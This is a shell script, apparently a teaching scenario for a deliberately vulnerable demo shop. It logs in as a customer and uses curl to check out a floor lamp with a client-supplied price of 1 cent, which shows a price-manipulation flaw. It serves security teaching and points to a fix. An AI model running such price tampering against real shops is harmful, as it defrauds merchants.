#!/bin/sh
# Scenario 07 - A06 Insecure Design: price manipulation at checkout.
#
# The checkout prices the cart from a client-supplied unit price when one is
# sent, instead of always using the catalogue price. A logged-in buyer can
# therefore set any price and have the order stored and confirmed at it.
# Targets only this demo shop.
#
# Usage: scenarios/07_price_manipulation.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"
JAR=$(mktemp)
trap 'rm -f "$JAR"' EXIT

show() {  # label  <json on stdin>
  python3 -I -c '
import json, sys
label = sys.argv[1]
d = json.load(sys.stdin)
cents = d.get("total_cents", d.get("subtotal_cents"))
print("  %-22s %8.2f EUR" % (label, cents / 100))' "$1"
}

echo "Target: $BASE"
echo "Logging in as ben@example.com (an ordinary customer)..."
curl -fsS -c "$JAR" -X POST "$BASE/api/login" \
  -H 'Content-Type: application/json' \
  --data '{"email":"ben@example.com","password":"fussball2024"}' > /dev/null
echo
echo "Shopping for product 3, the 'Long evening' floor lamp:"
curl -fsS -b "$JAR" -X POST "$BASE/api/cart/quote" \
  -H 'Content-Type: application/json' \
  --data '{"items":[{"product_id":3,"quantity":1}]}' | show "catalogue total:"

echo
echo "Checking out, but sending our own unit price of 1 cent:"
RESPONSE=$(curl -fsS -b "$JAR" -X POST "$BASE/api/orders" \
  -H 'Content-Type: application/json' \
  --data '{"items":[{"product_id":3,"quantity":1,"price_cents":1}],"name":"Ben","address":"Weg 2","payment":"demo_ok"}')
echo "$RESPONSE" | show "charged (incl. 4.90 shipping):"
ORDER_ID=$(printf '%s' "$RESPONSE" | python3 -I -c 'import json,sys; print(json.load(sys.stdin)["order_id"])')
echo
echo "Order $ORDER_ID is now in Ben's history, accepted by the shop."
echo "Done. See docs/scenarios/07-price-manipulation.en.md for how this would be fixed."
